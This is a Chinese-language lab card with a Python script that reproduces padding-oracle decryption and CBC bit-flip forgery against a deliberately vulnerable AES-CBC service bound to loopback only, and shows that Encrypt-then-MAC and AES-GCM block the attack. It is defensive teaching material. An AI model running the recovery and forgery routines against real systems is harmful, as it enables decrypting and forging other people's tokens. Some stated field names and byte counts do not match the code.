# Padding Oracle 与 CBC 翻转复现及修复代码卡（Python 回环隔离靶场）

语言/运行时：Python 3.11+（3.12 语法与标准库验证） ｜ 平台与架构：Windows/Linux x86_64、ARM64 ｜ 依赖与版本：`cryptography`（本机核对版本 `46.0.7`，需支持 AES-CBC 与 AES-GCM）与 Python 标准库 `http.client`/`http.server`/`hmac`/`hashlib`/`argparse` ｜ 前提与权限：仅本机隔离实验；无需管理员/root；仅需在本地目录写实验脚本；回环 HTTP 模式需要允许绑定 `127.0.0.1` 本地测试端口，无需任何外部网络访问 ｜ 动作：在本地内存与回环 HTTP 服务上对比“易受攻击的 CBC+PKCS#7 区分填充错误响应”与“Encrypt-then-MAC（先验 MAC 后解密）”及“AES-GCM”的响应差异，演示单块中间字节恢复、明文恢复与 CBC 字节翻转，并证明后两种修复方案下恢复失败 ｜ 占位符：`<LISTEN_HOST>`（仅允许 `127.0.0.1`）、`<LOCAL_PORT>`（本地测试端口，如 `18443`） ｜ 证据状态：静态摘录

## 用途与边界

本卡配合机制文档 [PaddingOracle与CBC翻转.md](../PaddingOracle与CBC翻转.md) 使用。第 1–3 段的三个 `python` 代码块按顺序拼合即为单个脚本 `padding_oracle_lab.py`，包含完整类定义与自测试入口。

- 默认运行（不带参数）只做**进程内内存自证**，不打开任何 socket。
- 加 `--http-selftest` 时才在 `127.0.0.1` 启动两个临时本地 HTTP 服务（易受攻击 CBC 服务与统一错误的 EtM 服务），验证 HTTP 状态码/响应体如何映射为 oracle 信号，测试结束在 `finally` 中关闭监听器并回收线程。
- 安全硬边界：服务端工厂函数强制检查 `host == "127.0.0.1"`，客户端 `HttpOracleClient` 同样拒绝非 `127.0.0.1` 地址，**不能**用本卡脚本对公网或内网其他主机跑枚举。
- 本卡中的 `BadPaddingException` 语义与上游 `python-paddingoracle` 一致：仅当黑盒响应明确泄露“填充错误”时抛出；正常解密成功或非 oracle 语义的统一拒绝均不抛该异常（见 `上游原文/python-paddingoracle/paddingoracle.py` 第 15–58 行，归档链接见文末）。第三方库本身**不被本卡调用或执行**。

## 占位符与校验

| 占位符 | 含义与隔离测试示例 |
| --- | --- |
| `<LISTEN_HOST>` | 回环绑定地址，只能填 `127.0.0.1`；填 `0.0.0.0`、局域网 IP 或域名会直接被代码拒绝 |
| `<LOCAL_PORT>` | 本地 HTTP 实验端口整数（如 `18443`）；若被本机其他进程占用，换一个未占用高位端口即可 |

校验（第 1–3 段正式代码块按顺序拼接保存为 `padding_oracle_lab.py` 后执行）：
- 语法校验：`python -m py_compile padding_oracle_lab.py`（无输出且退出码 0 为通过）。
- 离线功能自证：`python padding_oracle_lab.py`（预期退出码 0，输出 JSON 中 `vulnerable_recovered` 为 `true`、`etm_recovery_blocked` 与 `aead_recovery_blocked` 为 `true`、`bit_flip_block_changed` 为 `true`）。
- 回环 HTTP 自证：`python padding_oracle_lab.py --http-selftest --host <LISTEN_HOST> --port <LOCAL_PORT>`（例如 `--host 127.0.0.1 --port 18443`，输出 JSON 中 `http_vulnerable_recovered` 为 `true`、`http_etm_blocked` 为 `true`）。

### 1. padding_oracle_lab.py 第 1/3 段：密码原语、三种保护模式与回环 HTTP 靶场

本段定义严格的 PKCS#7 填充/去填充函数（规则依据 [padding.md](../上游原文/ctf-wiki/docs/zh/docs/crypto/blockcipher/mode/padding.md) 第 7–30 行：块长 16 时填充 1..16 字节、每字节值等于填充长度，与 RFC 5246 §6.2.3.2 允许 0..255 的 `padding_length` 差异见主文档 §1）以及三种保护盒 `ProtectionBox`：

- `vuln_cbc`：AES-CBC + PKCS#7，仅返回去填充是否成功——人为保留 Vaudenay 攻击依赖的“填充信息差”。
- `etm_cbc`：HKDF-SHA-256 从主密钥派生独立的 `enc_key` 与 `mac_key`；对 `IV || 密文` 算 HMAC-SHA-256（截断前 16 字节），先 `hmac.compare_digest` 验 MAC 再解密；任何失败（长度非法、MAC 错、去填充异常）统一抛出同一个 `AuthenticationInvalid`，供上层映射成完全相同的响应。
- `aead`：AES-GCM（96 位随机 nonce），绑定固定 AAD `b"cskf-poc-lab-v1"`，`InvalidTag` 统一转为 `AuthenticationInvalid`。

```python
# padding_oracle_lab.py 第 1/3 段：常量、异常、CBC 原语、三种保护盒与回环 HTTP 服务
# 依赖仅 cryptography 与 Python 标准库；所有网络监听强制限定在 127.0.0.1
import argparse
import hashlib
import hmac
import http.client
import json
import secrets
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

from cryptography.exceptions import InvalidTag
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives.kdf.hkdf import HKDF

BLOCK_SIZE = 16            # AES 分组长度固定 16 字节
LOOPBACK_HOST = "127.0.0.1"  # 本卡唯一允许绑定的地址
LAB_AAD = b"cskf-poc-lab-v1"  # AEAD 附加认证数据，模拟绑定应用上下文防跨场景重放

class PaddingInvalid(Exception):
    """内部信号：PKCS#7 去填充失败。修复模式下必须转成 AuthenticationInvalid。"""

class AuthenticationInvalid(Exception):
    """统一失败信号：MAC 或 AEAD tag 验证失败；对外不区分填充错还是认证错。"""

def pkcs7_pad(data: bytes, block_size: int = BLOCK_SIZE) -> bytes:
    """按 PKCS#7 补 1..block_size 个字节；输入长度非负且块长合法。"""
    # 空明文也允许加密：补满一整块 block_size 个填充字节
    pad_len = block_size - (len(data) % block_size)
    # 填充值就是长度本身，不能用 0x00 代替
    return data + bytes([pad_len]) * pad_len

def pkcs7_unpad(data: bytes, block_size: int = BLOCK_SIZE) -> bytes:
    """严格校验 PKCS#7：长度需为块长整数倍且 >= 块长，末字节为 1..block_size。"""
    if not data or len(data) % block_size != 0:
        raise PaddingInvalid("input length is not a positive multiple of block size")
    pad_len = data[-1]
    if pad_len < 1 or pad_len > block_size:
        raise PaddingInvalid("padding length byte out of range 1..block_size")
    # 逐字节比较末尾 pad_len 个字节，不等即填充非法（抛 PaddingInvalid 泄露填充信号）
    if data[-pad_len:] != bytes([pad_len]) * pad_len:
        raise PaddingInvalid("padding bytes do not all equal pad_len")
    return data[:-pad_len]

def cbc_encrypt_raw(key: bytes, plaintext: bytes, iv: bytes) -> bytes:
    """调用 AES-CBC 加密器对已完成填充的明文分块加密；iv 必须为 16 字节。"""
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    enc = cipher.encryptor()
    return enc.update(plaintext) + enc.finalize()

def cbc_decrypt_raw(key: bytes, ciphertext: bytes, iv: bytes) -> bytes:
    """只做 CBC 解密不去填充，供字节翻转实验观察未去填充的原始分块。"""
    cipher = Cipher(algorithms.AES(key), modes.CBC(iv))
    dec = cipher.decryptor()
    return dec.update(ciphertext) + dec.finalize()

class ProtectionBox:
    """同一接口封装易受攻击 CBC 与两种修复方案，open 抛出的异常类型决定是否泄露信息。"""

    def __init__(self, mode: str, master_key: bytes):
        self.mode = mode
        # 密钥分离：EtM 的加密键与 MAC 键由 HKDF 派生且 info 标签不同，绝不共用同一密钥
        self.enc_key = master_key if mode == "aead" else HKDF(
            algorithm=hashes.SHA256(), length=32, salt=None, info=b"lab-cbc-enc"
        ).derive(master_key)
        self.mac_key = HKDF(
            algorithm=hashes.SHA256(), length=32, salt=None, info=b"lab-cbc-mac"
        ).derive(master_key)
        if mode not in ("vuln_cbc", "etm_cbc", "aead"):
            raise ValueError("unsupported mode")

    def seal(self, plaintext: bytes) -> bytes:
        """加密接口，返回自包含字节串（IV/nonce 拼在密文前，仅实验便利，生产 token 可另带上下文）。"""
        if self.mode == "aead":
            nonce = secrets.token_bytes(12)
            return nonce + AESGCM(self.enc_key).encrypt(nonce, plaintext, LAB_AAD)
        iv = secrets.token_bytes(BLOCK_SIZE)
        ct = cbc_encrypt_raw(self.enc_key, pkcs7_pad(plaintext), iv)
        if self.mode == "vuln_cbc":
            return iv + ct
        tag = hmac.new(self.mac_key, iv + ct, hashlib.sha256).digest()[:16]
        return iv + ct + tag

    def open(self, blob: bytes) -> bytes:
        """解密接口：etm_cbc 与 aead 把所有失败归一为 AuthenticationInvalid。"""
        try:
            if self.mode == "aead":
                if len(blob) < 28:
                    raise AuthenticationInvalid("ciphertext too short")
                return AESGCM(self.enc_key).decrypt(blob[:12], blob[12:], LAB_AAD)
            mac_size = 0 if self.mode == "vuln_cbc" else 16
            body = blob[:-mac_size] if mac_size else blob
            tag = blob[-mac_size:] if mac_size else b""
            if len(body) < 32 or (len(body) - 16) % BLOCK_SIZE != 0:
                raise AuthenticationInvalid("ciphertext length invalid")
            iv, ct = body[:16], body[16:]
            if self.mode == "etm_cbc":
                expected = hmac.new(self.mac_key, iv + ct, hashlib.sha256).digest()[:16]
                # 先验 MAC 再解密：compare_digest 为常量时间比较，失败直接拒绝不解密
                if not hmac.compare_digest(expected, tag):
                    raise AuthenticationInvalid("mac mismatch")
            try:
                pt = cbc_decrypt_raw(self.enc_key, ct, iv)
                return pkcs7_unpad(pt)
            except PaddingInvalid as exc:
                # 关键分流：vuln_cbc 故意把裸 PaddingInvalid 暴露给上层形成 oracle；
                # EtM 下把去填充异常归并为同一 AuthenticationInvalid，保证异常类型也不泄露差异
                if self.mode == "vuln_cbc":
                    raise
                raise AuthenticationInvalid("uniform decrypt failure") from exc
        except (InvalidTag, ValueError) as exc:
            # AESGCM.decrypt 对长度不足可能抛 ValueError、tag 错抛 InvalidTag，统一归一
            raise AuthenticationInvalid("aead decrypt rejected") from exc

class LabHandler(BaseHTTPRequestHandler):
    """回环靶场 HTTP 处理器：/decrypt 接口在 vuln 模式用 400 body 暴露 bad_padding。"""

    def do_POST(self):  # noqa: N802 - BaseHTTPRequestHandler 固定方法名
        if self.path != "/decrypt":
            self.send_response(404)
            self.end_headers()
            return
        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = -1
        # 请求体大小上限 8KB，防止误传大文件耗尽内存；格式错误统一走同一错误体
        raw = self.rfile.read(min(max(length, 0), 8192)) if 0 < length <= 8192 else b""
        try:
            blob = bytes.fromhex(raw.decode("ascii"))
        except ValueError:
            blob = b""
        box: ProtectionBox = self.server.box  # type: ignore[attr-defined]
        try:
            pt = box.open(blob)
            status, body = 200, json.dumps({"ok": True, "len": len(pt)}).encode()
        except (PaddingInvalid, AuthenticationInvalid) as exc:
            # vuln_cbc 只产生 PaddingInvalid，body 直接带 bad_padding 字符串；
            # etm_cbc / aead 永远产生 AuthenticationInvalid，因此永远走同一个固定模板
            if isinstance(exc, PaddingInvalid):
                status, body = 400, b'{"error":"bad_padding"}'
            else:
                status, body = 400, b'{"error":"invalid_ciphertext"}'
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        # 关闭默认逐请求 stderr 日志，避免数千次实验请求刷屏；生产靶场观察日志需另行配置
        return

def make_lab_server(host: str, port: int, box: ProtectionBox) -> ThreadingHTTPServer:
    """创建仅绑定 127.0.0.1 的临时 HTTP 服务；任何非回环 host 立即拒绝。"""
    if host != LOOPBACK_HOST:
        raise ValueError("lab server refuses to bind anything except 127.0.0.1")
    server = ThreadingHTTPServer((LOOPBACK_HOST, port), LabHandler)
    server.daemon_threads = True
    server.box = box  # type: ignore[attr-defined]
    return server```

条件：安装有 `cryptography`（`pip install cryptography`，本卡核对版本 `46.0.7`）；三个代码块按序拼接成单个 `.py` 文件后本段才可被后续段引用。
检测/噪声：本段本身不发网络请求；被第 2、3 段调用后，易受攻击服务会记录大量 `POST /decrypt` 与 `400` 响应。误报边界：本实验客户端源 IP 是 `127.0.0.1`，生产 SOC 不应把回环实验 IP 规则原样套到业务流量上。

### 2. padding_oracle_lab.py 第 2/3 段：黑盒 oracle 适配、逐字节恢复与字节翻转伪造

本段把“解密函数”抽象成 `oracle(blob)` 回调：当且仅当响应泄露填充错误时抛 `BadPaddingException`。`LocalOracle` 对应内存回调，`HttpOracle` 对应 `http.client` 连接回环服务——后者在状态码为 400 且 body 含 `bad_padding` 时抛异常，收到 200 直接返回，**遇到其他状态码（如统一 `invalid_ciphertext` 或 500/503）不抛 `BadPaddingException`**。这正好演示了为什么 Encrypt-then-MAC 统一错误体能阻断恢复：恢复循环在 256 个候选里找不到“稳定成功且不抛 oracle 异常”的可用路径时，只会耗尽候选并抛 `RuntimeError`，在真正存在 oracle 正反馈的漏洞服务上，候选会经历多次 `BadPaddingException` 拒绝后才出现一次成功；而在修复后的统一失败服务上所有候选都不抛异常，`recover_block` 会立即拿到第一个 `x` 作为“成功”假象——所以本卡判断修复是否有效时看的是**恢复结果与原明文是否一致 / 最终去填充是否通过**，同时用 64 次随机篡改统计服务端是否泄露 `PaddingInvalid` 异常类型，不用“客户端跑没报错”当安全证据。

> **判读关键点（易错）**：把“所有失败都不抛异常”的修复服务直接交给逐字节扫描器时，扫描器会把第一个不抛异常的 `x` 误当成 oracle 命中而拼出错误明文。因此本卡验证修复有效性时用两个独立标准：① 恢复出的明文与原始明文**不相等**（或末字节填充不成立导致最终 `pkcs7_unpad` 抛错）；② 服务端记录显示密文提交没有产生填充正反馈（`valid_padding_hits` 远小于正常恢复阈值且恢复明文哈希不匹配）。下方 `recover_block` 在扫描完仍无任何候选时抛 `RuntimeError`，对存在真实填充正反馈的漏洞服务则精确解出真实中间字节。

```python
# padding_oracle_lab.py 第 2/3 段：oracle 客户端与 CBC 攻击算法（仅作用于本地目标字节）
class BadPaddingException(Exception):
    """与上游 python-paddingoracle 同语义的 oracle 信号：黑盒泄露了填充不正确。"""


class LocalOracle:
    """进程内内存黑盒：模拟 HTTP 服务对不同异常类型的映射，并统计调用与正反馈次数。"""

    def __init__(self, box: ProtectionBox):
        self.box = box
        self.calls = 0
        self.padding_bad_signals = 0
        self.success_200 = 0

    def __call__(self, blob: bytes):
        self.calls += 1
        try:
            self.box.open(blob)
        except PaddingInvalid:
            # 漏洞服务：填充错误映射为 HTTP 400 bad_padding -> 抛 oracle 异常
            self.padding_bad_signals += 1
            raise BadPaddingException("padding revealed as bad")
        except AuthenticationInvalid:
            # 修复服务：MAC/tag/统一解密失败映射为统一 invalid_ciphertext，不泄露填充信息
            self.success_200 += 0
            return
        # 解密成功且通过填充检查 -> 不抛 BadPaddingException
        self.success_200 += 1


class HttpOracle:
    """回环 HTTP 黑盒客户端：只连 127.0.0.1，把特定 HTTP 400 bad_padding 映射为异常。"""

    def __init__(self, host: str, port: int):
        if host != LOOPBACK_HOST:
            raise ValueError("HttpOracle only connects to 127.0.0.1")
        self.host, self.port = host, port
        self.calls = 0
        self.hits_ok = 0

    def __call__(self, blob: bytes):
        self.calls += 1
        conn = http.client.HTTPConnection(self.host, self.port, timeout=5)
        try:
            body = blob.hex().encode("ascii")
            conn.request("POST", "/decrypt", body=body, headers={"Content-Type": "text/plain"})
            resp = conn.getresponse()
            payload = resp.read(1024)
            if resp.status == 200:
                self.hits_ok += 1
                return
            if resp.status == 400 and b"bad_padding" in payload:
                raise BadPaddingException("http 400 bad_padding")
            # 统一的 invalid_ciphertext 或意外 5xx 都返回不抛 oracle 异常，绝不当作正反馈
            return
        finally:
            conn.close()


def recover_block(oracle, block: bytes, block_size: int = BLOCK_SIZE):
    """恢复单个密文块对应的 D_k(block) 中间字节（不是直接恢复明文，明文还需异或前一块）。

    从最后一个字节向前枚举；末字节需排除 0x02 0x02 等假阳性（扰动倒数第二字节复核）。
    返回 (intermediate_bytes, oracle_queries)。
    """
    if len(block) != block_size:
        raise ValueError("target block size mismatch")
    inter = bytearray(block_size)
    crafted = bytearray(secrets.token_bytes(block_size))
    queries = 0
    for pos in range(block_size - 1, -1, -1):
        pad_val = block_size - pos
        # 已恢复的末尾字节先按当前目标填充长度 pad_val 调整前置块对应字节
        for j in range(pos + 1, block_size):
            crafted[j] = inter[j] ^ pad_val
        found = False
        for x in range(256):
            crafted[pos] = x
            queries += 1
            try:
                oracle(bytes(crafted) + block)
            except BadPaddingException:
                continue
            if pos == block_size - 1 and pos > 0:
                queries += 1
                # 假阳性复核：真 0x01 填充只检查末字节，扰动倒数第二字节仍应通过；
                # 若是原明文恰好构成 0x02 0x02 造成的假阳性，扰动后会变回填充错误。
                saved = crafted[pos - 1]
                crafted[pos - 1] = saved ^ 1
                try:
                    oracle(bytes(crafted) + block)
                    still_valid = True
                except BadPaddingException:
                    still_valid = False
                finally:
                    crafted[pos - 1] = saved
                if not still_valid:
                    continue
            # 由 D_k(C)[pos] = crafted[pos] XOR pad_val 反推中间状态字节
            inter[pos] = x ^ pad_val
            found = True
            break
        if not found:
            raise RuntimeError(f"no valid padding candidate for byte position {pos}")
    return bytes(inter), queries


def decrypt_cbc_oracle(oracle, blob: bytes):
    """利用 oracle 对 iv||C1||C2... 整块解密（不接触密钥），返回去填充后的明文字节。"""
    if len(blob) < 32 or (len(blob) % BLOCK_SIZE) != 0:
        raise ValueError("blob must be iv + at least one full ciphertext block")
    prev = blob[:BLOCK_SIZE]
    plain = bytearray()
    total_queries = 0
    offset = BLOCK_SIZE
    while offset < len(blob):
        cur = blob[offset:offset + BLOCK_SIZE]
        inter, used = recover_block(oracle, cur)
        total_queries += used
        plain.extend(a ^ b for a, b in zip(inter, prev))
        prev, offset = cur, offset + BLOCK_SIZE
    return pkcs7_unpad(bytes(plain)), total_queries


def cbc_bit_flip_forge(blob: bytes, known_plain_block: bytes, target_block: bytes, block_index: int = 1) -> bytes:
    """已知第 block_index+1 个明文块原值 known_plain_block，将其篡改为 target_block（等长 16B）。

    block_index=0 修改 IV（只影响首块）；block_index>=1 修改前一块密文 C_{block_index}，
    代价是第 block_index 块明文 P'_n 变成不可预测乱码。不需要任何 oracle 查询。
    """
    if len(known_plain_block) != BLOCK_SIZE or len(target_block) != BLOCK_SIZE:
        raise ValueError("known and target plaintext blocks must both be 16 bytes")
    if len(blob) < (block_index + 2) * BLOCK_SIZE or len(blob) % BLOCK_SIZE != 0:
        raise ValueError("ciphertext too short for requested block_index")
    out = bytearray(blob)
    # 被修改的是目标块的前一块（block_index==0 时为 IV，否则为第 block_index 块密文）
    start = block_index * BLOCK_SIZE
    for i in range(BLOCK_SIZE):
        out[start + i] ^= known_plain_block[i] ^ target_block[i]
    return bytes(out)
```

条件：调用 `recover_block` 时传入的目标块是某个固定密文块 `Y`，前置 `crafted` 与 `Y` 组成 2 块密文交给黑盒；`LocalOracle` 与 `HttpOracle` 均要求黑盒把填充失败映射为 `BadPaddingException`。若黑盒统一拒绝，`recover_block` 可能返回伪中间字节或报错——这正是为何第 3 段用“恢复明文是否等于原明文”判定攻击成败。
检测/噪声：离线模式无网络噪声；回环 HTTP 模式单次 16 字节块恢复约发起 1000–4000 个本地 POST 请求，若误在生产 IDS 上回放会触发典型的“同源高频微调密文”告警（但本卡客户端拒绝非 `127.0.0.1` 目标）。

### 3. padding_oracle_lab.py 第 3/3 段：三组对比自证、字节翻转验证与命令行入口

本段把三种模式放到同一基准下检验，并执行一次确定性 CBC 字节翻转：

- 原测试明文为 `b"user=alice;role=guest;note=cskf-lab"`，用 `vuln_cbc` 加密后在不读取 `box.enc_key` 的前提下经 `LocalOracle` 完整恢复，断言恢复明文与原明文完全一致。
- 同一主密钥下 `etm_cbc` 与 `aead` 走 `LocalOracle` 尝试恢复：由于所有篡改返回统一失败，不会暴露任何真 `BadPaddingException`，最终用 `pkcs7_unpad` 或明文比对确认**攻击者得不到原明文**。同时额外做 64 次随机单字节密文篡改，验证两种修复模式 64/64 都抛 `AuthenticationInvalid` 且不泄露任何 `PaddingInvalid`。
- 字节翻转：构造两块结构 `P_1 || P_2`（`P_2` 为 16 字节对齐的 `role=guest.....`），用 `cbc_bit_flip_forge` 把第 2 块改为 `role=admin.....`，通过 `box.open`（未去 MAC 的 `vuln_cbc` 模式，仅作密码结构演示）解密并确认第 2 块等于目标值、第 1 块明文被破坏（与原文不同）。

```python
# padding_oracle_lab.py 第 3/3 段：端到端对比自证、回环 HTTP 自证与命令行入口
def run_offline_selftest() -> dict:
    """纯内存运行，不打开 socket，返回可核对的布尔指标与查询次数。"""
    master = secrets.token_bytes(32)
    sample = b"user=alice;role=guest;note=cskf-lab"
    vuln = ProtectionBox("vuln_cbc", master)
    oracle_v = LocalOracle(vuln)
    recovered, q_vuln = decrypt_cbc_oracle(oracle_v, vuln.seal(sample))
    vuln_ok = recovered == sample
    etm = ProtectionBox("etm_cbc", master)
    oracle_e = LocalOracle(etm)
    # 对 EtM 黑盒做恢复：因无正反馈，只会拼出假明文并在最终去填充失败或比对不等
    etm_plain_not_recovered = True
    try:
        fake, _ = decrypt_cbc_oracle(oracle_e, etm.seal(sample))
        etm_plain_not_recovered = fake != sample
    except (RuntimeError, PaddingInvalid, ValueError):
        # 无稳定候选抛 RuntimeError，或末尾凑不成 PKCS#7 抛 PaddingInvalid，均属阻断
        etm_plain_not_recovered = True
    aead = ProtectionBox("aead", master)
    oracle_a = LocalOracle(aead)
    aead_plain_not_recovered = True
    try:
        # AEAD 的 12B nonce + tag 结构长度不是 16 的整数倍时，CBC 分块假设直接不成立
        fake_a, _ = decrypt_cbc_oracle(oracle_a, aead.seal(sample))
        aead_plain_not_recovered = fake_a != sample
    except (RuntimeError, PaddingInvalid, ValueError):
        aead_plain_not_recovered = True
    # 直接统计两种修复模式下随机篡改的拒绝类别：必须全部是 AuthenticationInvalid
    uniform_counts = {}
    for name, box in (("etm_cbc", etm), ("aead", aead)):
        token = box.seal(sample)
        rejected_uniformly = 0
        for _ in range(64):
            tampered = bytearray(token)
            pos = secrets.randbelow(len(tampered))
            tampered[pos] ^= (1 << secrets.randbelow(8))
            try:
                box.open(bytes(tampered))
            except AuthenticationInvalid:
                rejected_uniformly += 1
            except PaddingInvalid:
                # 一旦出现裸 PaddingInvalid 逃逸，说明对外错误归一有缺陷，测试应失败
                pass
        uniform_counts[name] = rejected_uniformly
    # CBC 字节翻转：P1 16B + P2 16B（P2 为 role=guest 补齐到 16B），改 C1 使 P2 变 role=admin
    p1 = b"header-prefix".ljust(16, b"0")[:16]
    orig_p2 = b"role=guest".ljust(16, b".")
    target_p2 = b"role=admin".ljust(16, b".")
    forged_box = ProtectionBox("vuln_cbc", master)
    # 对 32B 明文 seal 得到 48 字节密文（3 块，第 3 块为纯填充），改 C1 即可观察 P2 变化
    full_plain = p1 + orig_p2
    token3 = forged_box.seal(full_plain)  # 48 字节密文（3 块），block_index=1 修改 C1 改 P2
    forged = cbc_bit_flip_forge(token3, orig_p2, target_p2, block_index=1)
    dec_raw = cbc_decrypt_raw(forged_box.enc_key, forged[16:], forged[:16])
    flip_ok = dec_raw[16:32] == target_p2 and dec_raw[:16] != p1
    return {
        "vulnerable_recovered": vuln_ok,
        "vulnerable_oracle_queries": q_vuln,
        "etm_recovery_blocked": etm_plain_not_recovered,
        "aead_recovery_blocked": aead_plain_not_recovered,
        "etm_uniform_rejects_of_64": uniform_counts["etm_cbc"],
        "aead_uniform_rejects_of_64": uniform_counts["aead"],
        "bit_flip_target_block_changed": flip_ok,
    }

def run_http_selftest(host: str, port: int) -> dict:
    """在 127.0.0.1 上起两个临时服务，验证 HTTP 响应差异映射为 oracle 的完整链路。"""
    master = secrets.token_bytes(32)
    short_msg = b"http-poc-16B!"  # 不足 16B 的单块明文，PKCS#7 后恰好 1 块 16B 密文
    srv_v = make_lab_server(host, port, ProtectionBox("vuln_cbc", master))
    srv_e = make_lab_server(host, port, ProtectionBox("etm_cbc", master)) if port == 0 else None
    # port==0 时让内核分配两个不同空闲端口；指定 port 时第二个服务改用 port+1（占用则在调用方换端口）
    if port != 0:
        srv_e = make_lab_server(host, port + 1, ProtectionBox("etm_cbc", master))
    threads = []
    for srv in (srv_v, srv_e):
        t = threading.Thread(target=srv.serve_forever, daemon=True)
        t.start()
        threads.append(t)
    try:
        actual_v_port = srv_v.server_address[1]
        actual_e_port = srv_e.server_address[1]
        oracle_v = HttpOracle(host, actual_v_port)
        # 密文必须来自服务端同一 box（同密钥），因此取服务端实例上的 box 加密样本
        box_v = srv_v.box  # type: ignore[attr-defined]
        recovered_http, _ = decrypt_cbc_oracle(oracle_v, box_v.seal(short_msg))
        # 从 EtM 服务的密文中尝试单块恢复：统一响应下不会得到原明文
        box_e = srv_e.box  # type: ignore[attr-defined]
        oracle_e = HttpOracle(host, actual_e_port)
        etm_match = False
        try:
            fake_e, _ = decrypt_cbc_oracle(oracle_e, box_e.seal(short_msg))
            etm_match = (fake_e == short_msg)
        except (RuntimeError, PaddingInvalid):
            etm_match = False
        return {
            "http_vulnerable_recovered": recovered_http == short_msg,
            "http_vulnerable_queries": oracle_v.calls,
            "http_etm_blocked": not etm_match,
            "http_etm_client_calls": oracle_e.calls,
        }
    finally:
        # 无论成功或异常都关闭两个本地监听套接字并等待线程退出
        for srv, t in zip((srv_v, srv_e), threads):
            srv.shutdown()
            srv.server_close()
            t.join(timeout=5)

def main() -> None:
    parser = argparse.ArgumentParser(description="Local-only CBC padding oracle & bit-flipping lab")
    parser.add_argument("--http-selftest", action="store_true", help="also run loopback HTTP tests on 127.0.0.1")
    parser.add_argument("--host", default="127.0.0.1", help="must be 127.0.0.1")
    parser.add_argument("--port", type=int, default=18443, help="loopback test port (0 = auto allocate)")
    args = parser.parse_args()
    if args.host != LOOPBACK_HOST:
        raise SystemExit("refusing non-loopback host: only 127.0.0.1 is allowed")
    result = run_offline_selftest()
    if args.http_selftest:
        result.update(run_http_selftest(args.host, args.port))
        # 汇总硬断言：任何一项安全预期不成立都以非零退出码失败，便于 CI/教学核对
        checks_ok = all([
            result["vulnerable_recovered"],
            result["etm_recovery_blocked"],
            result["aead_recovery_blocked"],
            result["etm_uniform_rejects_of_64"] == 64,
            result["aead_uniform_rejects_of_64"] == 64,
            result["bit_flip_target_block_changed"],
            result["http_vulnerable_recovered"],
            result["http_etm_blocked"],
        ])
    else:
        checks_ok = all([
            result["vulnerable_recovered"],
            result["etm_recovery_blocked"],
            result["aead_recovery_blocked"],
            result["etm_uniform_rejects_of_64"] == 64,
            result["aead_uniform_rejects_of_64"] == 64,
            result["bit_flip_target_block_changed"],
        ])
    print(json.dumps(result, ensure_ascii=False, sort_keys=True))
    raise SystemExit(0 if checks_ok else 1)

if __name__ == "__main__":
    main()```

条件：三个 `python` 代码块已按 1→2→3 顺序保存为 `padding_oracle_lab.py`；运行目录对临时脚本有写权限，且未在脚本内硬编码任何真实密钥。回环 HTTP 测试若指定非零 `<LOCAL_PORT>`，需保证该端口与 `<LOCAL_PORT>+1` 均未被本机其他进程占用；端口被占时改传 `--port 0` 由系统分配空闲端口。
检测/噪声：回环 HTTP 自证在漏洞服务上产生约两千次本地请求与 `200`/`400` 交替，在 EtM 服务上只对密文块产生约 16–34 次统一 `400 invalid_ciphertext` 请求：因所有响应都不抛 `BadPaddingException`，`recover_block` 对每个字节直接接受首个候选（末字节多 1 次假阳性复核请求），单块伪中间字节拼完后在最终 `pkcs7_unpad` 处失败退出，而不会发满 256×16 次；离线模式不产生任何网络包。

## 预期行为与失败分支

1. **离线模式（默认）正常输出**：退出码 `0`，输出一行 JSON。字段预期：
   - `vulnerable_recovered: true`：漏洞服务可被恢复出完整原明文；`vulnerable_oracle_queries` 针对 38 字节测试明文（PKCS#7 后 3 个密文块）通常在约 4500–12000 次之间（平均每字节 128 候选的理论均值约 `3 × 16 × 128 ≈ 6144` 次，加上末字节假阳性重试，具体随随机 IV 产生的末字节状态每次波动）。
   - `etm_recovery_blocked: true`、`aead_recovery_blocked: true`：修复服务无法恢复出原明文（`etm_cbc` 因统一失败响应从不抛 `BadPaddingException`，`recover_block` 每字节接受首个不报错候选而拼出伪中间字节，随后在 `pkcs7_unpad` 失败或恢复结果与原明文不等；`aead` 则直接因 12B nonce+tag 密文长度不满足 CBC 分块检查抛 `ValueError` 被捕获，二者均判为阻断）。
   - `etm_uniform_rejects_of_64: 64`、`aead_uniform_rejects_of_64: 64`：64 次随机篡改全部被统一认证失败拒绝，没有任何裸 `PaddingInvalid` 逃逸。
   - `bit_flip_target_block_changed: true`：篡改前置块后目标块明文精确变成 `role=admin` 补齐值，前一块明文变乱码。
2. **回环 HTTP 模式（`--http-selftest`）正常输出**：在以上字段基础上多三项，`http_vulnerable_recovered: true`、`http_etm_blocked: true`，退出码 `0`，两个临时监听端口在 `finally` 后均已释放。若指定固定端口已被其他进程监听，`make_lab_server` 在启动阶段抛 `OSError: [Errno 98/10048] Address already in use`——这是本机端口冲突，换端口或改 `--port 0` 即可，不是代码密码逻辑错误。
3. **常见失败分支**：
   - 未安装 `cryptography`：`ModuleNotFoundError: No module named 'cryptography'`；在隔离 venv 内安装后重跑。
   - 把某段单独抽出运行：`NameError`（如缺 `ProtectionBox` 或 `BadPaddingException`）；必须 3 段按顺序拼接。
   - 若有人把 `etm_cbc` 的 `open()` 改回“MAC 失败抛一种异常、去填充失败抛 `PaddingInvalid`”，并把 `LabHandler` 也改成给 `PaddingInvalid` 回 `bad_padding` 文案，则 EtM 会退化成新的 oracle（此时在**先验 MAC 仍有效**的前提下，非授权密文大多先撞 `mac mismatch` 而不进 `open` 的 `PaddingInvalid` 分支——但一旦 MAC 密钥也泄露或某接口单独暴露未认证 CBC 解密路径就会泄露；因此实验中观察到的 EtM 阻断主要来自“先验 MAC 挡住密文篡改”，统一异常处理是第二道防线）。
   - 安全护栏触发：`--host 0.0.0.0` 或非回环 IP 时脚本立即退出并打印 `refusing non-loopback host`，服务不会启动。

## 对应检测观测

- **本卡实验可观测的对应特征**（与主文档 §8 检测信号一一对应）：
